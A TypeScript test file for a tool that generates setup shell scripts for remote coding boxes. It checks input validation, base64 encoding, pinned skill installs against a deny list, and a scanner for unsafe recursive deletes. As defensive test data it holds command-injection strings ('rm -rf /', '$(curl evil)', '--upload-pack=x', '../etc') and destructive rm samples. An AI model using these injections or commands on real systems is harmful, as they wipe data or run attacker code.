import assert from 'node:assert/strict';
import { test } from 'node:test';
import { CLOUD_SKILLS, PLUGIN_DIR, PLUGIN_REPO, PreworkInputError, contextJson, describeUnpushed, isDeniedSkill, outboxReadScript, parseOutboxRead, parseUnpushed, pluginRefreshScript, preworkScript, skillsInstallScript, unpushedScript } from './prework.ts';
import { shellLine } from './session.ts';

const ok = { repo: 'makerdock/shephrd', branch: 'feat/docs-tweak-1a2b', base: 'main', brief: "Fix it'; rm -rf / #\n$(curl evil)" };

test('the brief is base64 in the script, never raw shell', () => {
  const s = preworkScript(ok);
  assert.ok(!s.includes('rm -rf /'));
  assert.ok(!s.includes('$(curl evil)'));
  assert.ok(s.includes(Buffer.from(ok.brief).toString('base64')));
  assert.match(s, /git switch --quiet -c 'feat\/docs-tweak-1a2b' 'origin\/main'/);
  assert.match(s, /SHEPHRD_PREWORK_OK/);
});

test('branch, repo and base are validated before they reach the script', () => {
  assert.throws(() => preworkScript({ ...ok, branch: "feat/x'; rm -rf ~" }), PreworkInputError);
  assert.throws(() => preworkScript({ ...ok, branch: 'main' }), PreworkInputError);
  assert.throws(() => preworkScript({ ...ok, repo: 'a/b/c' }), PreworkInputError);
  assert.throws(() => preworkScript({ ...ok, repo: "a/b'c" }), PreworkInputError);
  assert.throws(() => preworkScript({ ...ok, base: '--upload-pack=x' }), PreworkInputError);
  assert.throws(() => unpushedScript('../etc'), PreworkInputError);
});

test('the outbox read script and its parse', () => {
  assert.match(outboxReadScript(10), /tail -c \+11/);
  assert.deepEqual(parseOutboxRead('42\n{"a":1}\n'), { size: 42, chunk: '{"a":1}\n' });
  assert.deepEqual(parseOutboxRead('0\n'), { size: 0, chunk: '' });
  assert.equal(parseOutboxRead('nope\n'), null);
  assert.equal(parseOutboxRead(''), null);
});

test('unpushed facts: parsed, and anything unreadable is never "safe"', () => {
  assert.deepEqual(describeUnpushed(parseUnpushed('{"readable":true,"uncommitted":0,"unpushed":0,"upstream":1,"branch":"feat/x"}')), []);
  assert.deepEqual(describeUnpushed(parseUnpushed('{"readable":true,"uncommitted":1,"unpushed":1,"upstream":0}')), ['1 uncommitted file', '1 unpushed commit (branch never pushed)']);
  assert.equal(describeUnpushed(parseUnpushed('')).length, 1);
  assert.equal(describeUnpushed(parseUnpushed('garbage')).length, 1);
  assert.equal(describeUnpushed(parseUnpushed('{"readable":false}')).length, 1);
  // A missing or negative count counts as one, not zero.
  assert.deepEqual(describeUnpushed(parseUnpushed('{"readable":true,"uncommitted":-1,"upstream":1}')), ['1 uncommitted file', '1 unpushed commit']);
});

test('shellLine quotes anything a shell would interpret', () => {
  assert.equal(shellLine(['instabox', 'ssh', 'm_1', '--', '-t', 'tmux']), 'instabox ssh m_1 -- -t tmux');
  assert.equal(shellLine(['echo', "it's $(x)"]), `echo 'it'\\''s $(x)'`);
});

// ---- #191: context.json, plugin refresh, pinned skills, and safe deletes -----------------------------------------

const decoded = (s: string) => [...s.matchAll(/echo '([A-Za-z0-9+/=]+)' \| base64 -d/g)].map((m) => Buffer.from(m[1]!, 'base64').toString('utf8'));

test('prework writes context.json (base64), defaulting to a Project agent', () => {
  const withCtx = preworkScript({ ...ok, context: { level: 'project', workspace: 'shephrd', parent: 'w13P', skill: 'shephrd-project' } });
  assert.match(withCtx, /base64 -d > "\$HOME\/\.shephrd\/context\.json"/);
  assert.ok(decoded(withCtx).includes(JSON.stringify({ v: 1, level: 'project', workspace: 'shephrd', parent: 'w13P', skill: 'shephrd-project' })));
  assert.ok(decoded(preworkScript(ok)).includes(JSON.stringify({ v: 1, level: 'project', workspace: '' })));
  assert.equal(JSON.parse(contextJson({ level: 'worker', workspace: `a\nb${'x'.repeat(200)}` })).workspace.length, 80);
  assert.throws(() => contextJson({ level: 'root' as 'project', workspace: '' }), PreworkInputError);
  assert.throws(() => contextJson({ level: 'project', workspace: '', parent: "w'; rm" }), PreworkInputError);
  assert.throws(() => contextJson({ level: 'project', workspace: '', skill: '../x' }), PreworkInputError);
  // Late-note markers from an earlier Session in this box are cleared with the inbox.
  assert.match(preworkScript(ok), /rm -rf "\$HOME\/\.shephrd\/inbox" "\$HOME\/\.shephrd\/pending"/);
});

test('prework reinstalls the shephrd plugin from the fetched base branch, before Claude Code starts', () => {
  const s = preworkScript(ok);
  const at = (needle: string) => {
    const i = s.indexOf(needle);
    assert.ok(i >= 0, `missing: ${needle}`);
    return i;
  };
  const fetched = at('git fetch --quiet origin');
  const archive = at("git archive 'origin/main' .claude-plugin plugins/claude-code");
  const add = at(`claude plugin marketplace add '${PLUGIN_DIR}'`);
  const install = at('claude plugin install shephrd@shephrd');
  const tmux = at('tmux new-session');
  assert.ok(fetched < archive && archive < add && add < install && install < tmux);
  // Not Shephrd's repo: the plugin comes from Shephrd's default branch instead.
  assert.ok(s.includes(`git clone --quiet --depth 1 'https://github.com/${PLUGIN_REPO}.git'`));
  // A failed refresh warns; it never fails prework.
  assert.match(s, /if refresh_plugin; then .* else echo 'warning: /);
  assert.throws(() => pluginRefreshScript("main'; x"), PreworkInputError);
});

test('prework installs exactly the pinned skill allowlist, and no denied skill', () => {
  const s = preworkScript(ok);
  assert.deepEqual(CLOUD_SKILLS.map((x) => x.name).sort(), ['fleet-dispatch', 'fleet-task', 'to-issues']);
  for (const sk of CLOUD_SKILLS) {
    assert.match(sk.ref, /^[0-9a-f]{40}$/, `${sk.name} is pinned to a full SHA`);
    assert.ok(s.includes(`install_skill '${sk.name}' '${sk.repo}' '${sk.ref}' '${sk.path}'`), sk.name);
  }
  const installed = [...s.matchAll(/^install_skill '([^']+)'/gm)].map((m) => m[1]);
  assert.deepEqual(installed, CLOUD_SKILLS.map((x) => x.name));
  for (const denied of ['composio', 'swift-lsp', 'simfleet', 'asc-', 'gui-automation']) assert.ok(!s.includes(denied), `${denied} appears in prework`);
  for (const name of ['composio', 'composio-cli', 'swift-lsp', 'simfleet', 'asc-cli-usage', 'asc-release-flow', 'gui-automation']) {
    assert.ok(isDeniedSkill(name), name);
    assert.throws(() => skillsInstallScript([{ name, repo: 'a/b', ref: 'f'.repeat(40), path: name }]), PreworkInputError, name);
  }
  assert.throws(() => skillsInstallScript([{ name: 'x', repo: 'a/b', ref: 'main', path: 'x' }]), /full commit SHA/);
  assert.throws(() => skillsInstallScript([{ name: 'x', repo: 'a/b', ref: 'f'.repeat(40), path: '../x' }]), PreworkInputError);
  assert.throws(() => skillsInstallScript([{ name: 'x', repo: "a/b'", ref: 'f'.repeat(40), path: 'x' }]), PreworkInputError);
});

/**
 * Every `rm` with `-r` in a script whose target could expand to nothing, to `$HOME`, `~` or `/`: a variable that isn't
 * `${var:?}` (which aborts when empty), or a bare home or root. `$HOME/<literal>` is fine.
 */
function unsafeRemovals(script: string): string[] {
  const bad: string[] = [];
  for (const m of script.matchAll(/(?:^|[\s;&|{(])(?:\/bin\/)?rm\s+((?:-[A-Za-z]+\s+)+)([^;&|\n)]*)/g)) {
    if (!/r/i.test(m[1]!)) continue;
    for (const raw of m[2]!.trim().split(/\s+/).filter(Boolean)) {
      const a = raw.replace(/^['"]|['"]$/g, '');
      const flat = a.replace(/\$\{\w+:\?\}/g, 'X').replace(/^(\$HOME|\$\{HOME\}|~)\/(?=[^\s/$])/, '/H/');
      if (/^(\/|~|~\/|\$HOME\/?|\$\{HOME\}\/?|\/+\*?)$/.test(a) || flat.includes('$') || flat === '~' || flat.startsWith('~')) bad.push(raw);
    }
  }
  return bad;
}

test('the removal scanner catches what it must', () => {
  for (const s of ['rm -rf "$d"', 'rm -rf "$HOME/$x"', 'rm -rf ~', 'rm -rf "$HOME"', 'rm -rf /', 'x && rm -fr "$HOME/"', '/bin/rm -r "${t}"', 'rm -rf ~/']) assert.ok(unsafeRemovals(s).length, s);
  for (const s of ['rm -rf "$HOME/.shephrd/inbox"', "rm -rf '/data/x.tmp'", 'rm -rf "${t:?}"', 'rm -rf "$HOME/.claude/skills/${name:?}"', 'rm -f "$t"']) assert.deepEqual(unsafeRemovals(s), [], s);
});

test('no box script ever rm -rf an empty variable, $HOME, ~ or /', async () => {
  const { readdirSync, readFileSync } = await import('node:fs');
  const dir = new URL('.', import.meta.url);
  const samples: Record<string, unknown[]> = {
    preworkScript: [ok],
    outboxReadScript: [10],
    inboxWriteScript: [[{ id: 'a-1', json: '{}' }]],
    unpushedScript: ['makerdock/shephrd'],
    pluginRefreshScript: ['main'],
    skillsInstallScript: [],
    envWriteScript: ['SOME_KEY', 'value'],
    manifestScript: ['/data/work/shephrd/out.png', '/data/work/shephrd', 200],
    readScript: [[{ file: '/data/work/shephrd/out.png', offset: 0, length: 10 }]],
  };
  const seen: string[] = [];
  for (const f of readdirSync(dir).filter((x) => x.endsWith('.ts') && !x.endsWith('.test.ts'))) {
    const src = readFileSync(new URL(f, dir), 'utf8');
    const names = [...src.matchAll(/^export function (\w+Script)\(/gm)].map((m) => m[1]!);
    if (!names.length) continue;
    const mod = (await import(new URL(f, dir).href)) as Record<string, (...a: unknown[]) => string>;
    for (const name of names) {
      assert.ok(Object.hasOwn(samples, name), `${f} ${name}: add sample args to this test so its script is checked`);
      const script = mod[name]!(...samples[name]!);
      assert.deepEqual(unsafeRemovals(script), [], `${f} ${name}`);
      seen.push(name);
    }
  }
  assert.ok(seen.includes('preworkScript') && seen.includes('skillsInstallScript') && seen.includes('pluginRefreshScript'));
});
